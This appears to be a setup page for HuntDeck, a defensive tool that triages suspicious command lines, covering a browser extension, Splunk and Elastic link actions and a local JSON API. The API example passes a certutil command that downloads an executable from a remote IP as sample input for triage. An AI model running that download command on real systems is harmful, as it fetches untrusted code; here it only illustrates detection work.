# Add HuntDeck to your SIEM

You should not have to copy commands between windows all day. Pick the way that fits your tool.

## Browser extension, for any tool

It works in Chrome and Edge, on every page that lets you select text: Defender, Sentinel, Splunk, Elastic, CrowdStrike or your ticket system.

1. [Download the extension](https://cybrintl.github.io/huntdeck/huntdeck-extension.zip) and unzip it to a folder that you keep.
2. Open `chrome://extensions` or `edge://extensions` and switch on "Developer mode".
3. Choose "Load unpacked" and select the folder.

Then select a command, right-click and choose "Check with HuntDeck".

The extension asks for one permission, to add that menu entry. It cannot read your pages. You can check that yourself, because [the whole code](https://github.com/cybrintl/huntdeck/blob/main/extension/background.js) fits on one screen. Some companies block extensions that are not in the store. Ask before you install it on a work computer.

## A link, for tools that support them

Put the command after `#c=` and, if you have it, the program that started it after `&p=`. Both must be URL-encoded:

```text
https://cybrintl.github.io/huntdeck/triage/#c=<command>&p=<parent>
```

**Splunk.** Create a workflow action of the type "link" with the method "get". Splunk [encodes the field values](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/10.2/workflow-actions/set-up-a-get-workflow-action) for you. Change the field names if yours are different:

```text
https://cybrintl.github.io/huntdeck/triage/#c=$CommandLine$&p=$ParentImage$
```

**Elastic.** In the data view, set the format of `process.command_line` to "Url" and use this [template](https://www.elastic.co/docs/explore-analyze/find-and-organize/data-views/field-formatters):

```text
https://cybrintl.github.io/huntdeck/triage/#c={{value}}
```

These two follow the vendors' documentation. They have not been tried on a live Splunk or Elastic system yet. If one needs a change, please [open an issue](https://github.com/cybrintl/huntdeck/issues).

## An API, for playbooks and closed networks

Run HuntDeck on your own machine. It needs [Node 22](https://nodejs.org/) and no internet connection. Download the [latest release](https://github.com/cybrintl/huntdeck/releases/latest), unzip it and start it:

```text
node huntdeck.mjs serve
```

It has the same pages, and an API that answers with JSON:

```text
curl -H "content-type: application/json" -d '{"alert": "certutil -urlcache -f http://203.0.113.7/a.exe a.exe"}' http://127.0.0.1:8080/api/triage
```

Send a command, the text of an event, or a whole export as `alert`. The answer has a `level` of `serious`, `check`, `unknown` or `normal`, the reasons, the reports, the matching rules and a finished `note` for the ticket. The API has no sign-in, so keep it on your own machine or behind your own proxy.

For a script, the same check works without a server. Exit code 3 means serious:

```text
node huntdeck.mjs triage --json export.csv
```

## What happens to the command

Everything after the `#` stays in your browser. Browsers do not send that part of an address to the server, and the page does its work on your computer. The address does stay in your browser history.
